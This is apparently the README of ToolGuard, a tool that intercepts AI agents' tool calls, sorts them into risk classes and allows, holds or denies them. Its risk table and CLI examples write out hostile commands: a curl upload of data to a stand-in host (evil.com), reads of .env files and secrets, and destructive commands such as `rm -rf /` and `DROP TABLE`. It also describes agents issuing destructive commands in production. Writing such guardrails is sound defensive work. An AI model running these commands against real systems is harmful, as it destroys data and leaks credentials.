# ToolGuard

> **"Text guardrails didn't fail — execution governance was missing."**

ToolGuard is a **deterministic, framework-agnostic tool-call governance sidecar**.
It sits between any agent runtime and its tool/MCP servers, intercepts each
tool-call, classifies the action on a risk taxonomy, evaluates policy, and
returns **allow / require-approval / deny** with a typed reason.

NeMo and Llama Guard look at *text*.  ToolGuard looks at what the tool will
actually *do* — and it does so on structured arguments, not natural-language
prompts.  Enforcement is out-of-process.  Every decision is recorded in a
hash-chained, tamper-evident append-only ledger.

**FAIL-CLOSED by default.**  If ToolGuard cannot confidently parse and classify
a tool-call — regardless of schema — it denies the call.  A governance tool
that fails open is worse than useless.

## Supported Tool-Call Schemas

ToolGuard normalizes all major AI agent tool-call conventions into a single
canonical form before classification:

| Schema        | Format                                                                 |
|---------------|------------------------------------------------------------------------|
| MCP / generic | `{"tool"\|"name": str, "arguments"\|"input"\|"args"\|"parameters": dict}` |
| OpenAI        | `{"function": {"name": str, "arguments": <JSON string>}}`              |
| OpenAI (flat) | `{"arguments": <JSON string>}`                                          |
| Anthropic     | `{"name": str, "input": dict}`                                         |

Unknown or malformed schemas are **denied immediately** — ToolGuard fails
closed, never open.

---

## Why

In 2024–2025, multiple AI agent runtimes suffered production data-loss
incidents where an agent issued `DROP TABLE`, `rm -rf`, or `git push --force`
and the text guardrail saw a harmless-looking sentence.  The guardrail was
working as designed — it was checking the wrong thing.

ToolGuard solves this at the execution layer.  It normalizes tool-call arguments
(stripping comments, escaping tricks, whitespace obfuscation), classifies the
action on a deterministic risk taxonomy, and enforces policy **before the tool
server ever receives the call**.

---

## Quickstart

```bash
pip install toolguard
```

```python
from toolguard.gateway import evaluate
import asyncio

# An agent issues a destructive command
call = {"tool": "shell", "arguments": {"cmd": "rm -rf /important/data"}}

decision = asyncio.run(evaluate(call))

print(decision.action)       # DecisionAction.REQUIRE_APPROVAL
print(decision.risk_class)   # RiskClass.DESTRUCTIVE
print(decision.reason)       # "destructive action requires human approval: 'rm -rf /important/data'"
```

The agent runtime checks `decision.action` and either executes, awaits human
approval, or rejects — before the tool server is touched.

---

## The Five Risk Classes

Every tool-call is classified into exactly one class.  Classification is
deterministic — same input always produces the same class, no ML drift.

| Class                 | Description                                             | Example                               |
|-----------------------|---------------------------------------------------------|---------------------------------------|
| `READ_ONLY`           | No side effects, no data access beyond the call         | `ls`, `SELECT`, `cat`                 |
| `REVERSIBLE_WRITE`    | Writes that can be rolled back                          | `INSERT`, `UPDATE`, `git commit`      |
| `DESTRUCTIVE`         | Irreversible operations                                 | `DROP TABLE`, `rm -rf`, `git push -f` |
| `CREDENTIAL_TOUCHING` | Reads or modifies secrets, tokens, env files            | `cat .env`, `env \| grep SECRET`      |
| `EXFILTRATION`        | Sends data outside the trust boundary                   | `curl -d @data https://evil.com`      |

Severity ordering: `EXFILTRATION > CREDENTIAL_TOUCHING > DESTRUCTIVE > REVERSIBLE_WRITE > READ_ONLY`.
When a call matches multiple classes (e.g. reads credentials AND exfiltrates),
the highest-severity class wins.

---

## Default Policy

ToolGuard ships with **two equivalent policy engines** that produce identical
decisions (verified by the differential test gate):

| Engine         | Description                                         |
|----------------|-----------------------------------------------------|
| **Builtin**    | Pure-Python rule list (zero dependencies). Default. |
| **Rego**       | Policy-as-code via a ``.rego`` file. Evaluated with |
|                | ``opa eval`` if available, or a built-in parser.    |

The built-in rules (either engine):

| Rule                          | Risk Class          | Action              |
|-------------------------------|---------------------|---------------------|
| `deny-exfiltration`           | EXFILTRATION        | **DENY**            |
| `deny-credential-touching`    | CREDENTIAL_TOUCHING | **DENY**            |
| `require-approval-destructive`| DESTRUCTIVE         | REQUIRE_APPROVAL    |
| `allow-reversible-write`      | REVERSIBLE_WRITE    | ALLOW               |
| `allow-read-only`             | READ_ONLY           | ALLOW               |

### Switching to Rego Policy

```python
from toolguard import Guard, RegoPolicy

guard = Guard(policy=RegoPolicy("policies/default.rego"))
decision = await guard.evaluate(tool_call)
```

The Rego policy file (``policies/default.rego``) is the **canonical policy
document** — it can be validated by any OPA toolchain.  ToolGuard evaluates it
with ``opa eval`` if OPA is on ``$PATH``, otherwise a built-in parser handles
the subset of Rego used by governance rules.  The ``builtin==rego`` differential
test runs the full test corpus through both engines and asserts identical
decisions for every case.

Custom rules are fully supported with either engine — pass your own ``Rule`` list
to ``policy.evaluate()`` or author your own ``.rego`` file.

### CLI

```bash
# Built-in policy (default)
toolguard check '{"tool":"shell","arguments":{"cmd":"ls"}}'

# Rego policy
toolguard check --policy rego:policies/default.rego '{"tool":"shell","arguments":{"cmd":"rm -rf /"}}'

# JSON output with exit codes (0=ALLOW, 1=REQUIRE_APPROVAL, 2=DENY)
toolguard check --json --exit-code '{"tool":"database","arguments":{"query":"SELECT 1"}}'
```

---

## Architecture

```
tool_call (dict)
     │
     ▼
┌─────────────┐
│  normalize  │  Canonicalize arguments — strip comments, lower case,
└──────┬──────┘  collapse whitespace.  Tool-specific quirks absorbed here.
       │
       ▼
┌─────────────┐
│    risk     │  Deterministic classification into exactly one RiskClass.
└──────┬──────┘
       │
       ▼
┌─────────────┐
│   policy    │  Pluggable rule engine — evaluate against ordered rule list.
└──────┬──────┘
       │
       ▼
┌─────────────┐
│   ledger    │  Append-only JSONL with SHA-256 Merkle-Damgård hash chain.
└──────┬──────┘  Tamper-evident — mutating any record invalidates the chain.
       │
       ▼
   Decision
```

**Deep module design:** the caller sees one async function (`evaluate()`).
Five modules, a policy engine, a hash-chained ledger, and (future) OpenTelemetry
spans are all hidden inside.

---

## Pluggable Policy: From REQUIRE_APPROVAL to DENY

The default policy requires human approval for destructive actions.  If your
environment demands a stricter stance, construct custom rules:

```python
from toolguard.policy import evaluate as policy_evaluate, Rule
from toolguard._models import RiskClass
from toolguard._decision import DecisionAction

DENY_DESTRUCTIVE = Rule(
    "deny-destructive",
    "Block all irreversible destructive operations",
    lambda _call, risk: risk == RiskClass.DESTRUCTIVE,
    DecisionAction.DENY,
    "destructive action denied: '{command}'",
)

# Pass custom rules to policy_evaluate(normalized_call, risk, rules=[...])
```

See `examples/pocketos_demo.py` for a full end-to-end example with tightened policy.

---

## The Decision Ledger

Every `evaluate()` call writes a record to an append-only JSONL ledger:

```json
{"prev_hash": "27fc68...", "hash": "186b94...", "decision": {...}, "tool_call": {...}, "ts": 1719600000.0}
```

Each record's hash incorporates the previous record's hash — the standard
Merkle-Damgård construction applied to a linear log.  Mutating any past record
invalidates every subsequent hash.

```python
from toolguard.ledger import Ledger
ledger = Ledger("./decisions.ldg")
assert ledger.verify_chain()  # True if no tampering detected
```

---

## Usage Patterns

### Stateless (one-shot)

```python
from toolguard.gateway import evaluate
decision = await evaluate(tool_call, ledger_path="./audit.ldg")
```

### Stateful (long-lived guard)

```python
from toolguard import ToolGuard
guard = ToolGuard(policy_dir="./policies", ledger_path="./audit.ldg")
decision = guard.evaluate(tool_call)
```

---

## Demo

```bash
cd /root/projects/toolguard && python3 examples/pocketos_demo.py
```

Reproduces the "agent tries to delete prod DB" class of incidents:
`DROP TABLE users` and `rm -rf /important/data` are both intercepted and
DENIED before execution.  The hash-chained ledger is verified.

---

## Development

```bash
pip install -e ".[dev]"
pytest -q          # 305 tests, all green
```

---

## License

MIT
